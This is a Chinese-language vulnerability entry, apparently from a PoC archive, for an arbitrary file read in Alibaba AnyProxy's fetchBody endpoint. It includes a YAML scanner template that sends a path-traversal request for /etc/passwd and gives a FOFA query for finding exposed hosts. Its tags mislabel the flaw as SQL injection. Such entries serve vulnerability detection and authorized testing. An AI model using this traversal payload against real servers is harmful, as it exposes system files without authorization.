---
title: 'alibaba-anyproxy-fetchbody-anyfile-read: Alibaba AnyProxy fetchBody 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 阿里云
product: Alibaba AnyProxy
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/alibaba-anyproxy-fetchbody-anyfile-read.yaml
biupoc_url: https://poc.biu.life/ti/dX5gPZGBnE4ziSeCJGNvwB-5JHspYqOZo5i9_Xlv-bDR_mGGxoOqC4xhKioKrFivo5XqOmZj2_3b9eZVlZujt8-Gs0wF9_k6ZoTJr7rz7fCB8Z3uube9zXhxkCv6_GN-4Bu81dmM_1YSOg
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/Alibaba-AnyProxy-fetchBody-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/2582.html
- https://cn-sec.com/archives/2024692.html
- https://github.com/alibaba/anyproxy/issues/391
- https://www.ddpoc.com/DVB-2021-2975.html
---

# alibaba-anyproxy-fetchbody-anyfile-read: Alibaba AnyProxy fetchBody 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dX5gPZGBnE4ziSeCJGNvwB-5JHspYqOZo5i9_Xlv-bDR_mGGxoOqC4xhKioKrFivo5XqOmZj2_3b9eZVlZujt8-Gs0wF9_k6ZoTJr7rz7fCB8Z3uube9zXhxkCv6_GN-4Bu81dmM_1YSOg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Alibaba AnyProxy
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Alibaba AnyProxy 低版本存在任意文件读取，通过漏洞，攻击者可以获取服务器敏感信息。漏洞影响：Alibaba AnyProxy < 4.0.10fofa: "anyproxy"

## PoC

```yaml
id: alibaba-anyproxy-fetchbody-anyfile-read

info:
  name: Alibaba AnyProxy fetchBody 任意文件读取漏洞
  author: daffainfo
  severity: high
  verified: true
  description: |-
    Alibaba AnyProxy 低版本存在任意文件读取，通过漏洞，攻击者可以获取服务器敏感信息。漏洞影响：Alibaba AnyProxy < 4.0.10
    fofa: "anyproxy"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/Alibaba%20AnyProxy%20fetchBody%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  tags: anyproxy,sqli
  created: 2025/03/21

rules:
  r0:
    request:
      method: GET
      path: /fetchBody?id=1/../../../../../../../../etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_alibaba-anyproxy-fetchbody-anyfile-read-alibaba-anyproxy-fetchbody-任意文件读取漏洞.yaml`](../../pocs/2025/2025_alibaba-anyproxy-fetchbody-anyfile-read-alibaba-anyproxy-fetchbody-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/alibaba-anyproxy-fetchbody-anyfile-read.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/Alibaba-AnyProxy-fetchBody-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/2582.html
- https://cn-sec.com/archives/2024692.html
- https://github.com/alibaba/anyproxy/issues/391
- https://www.ddpoc.com/DVB-2021-2975.html
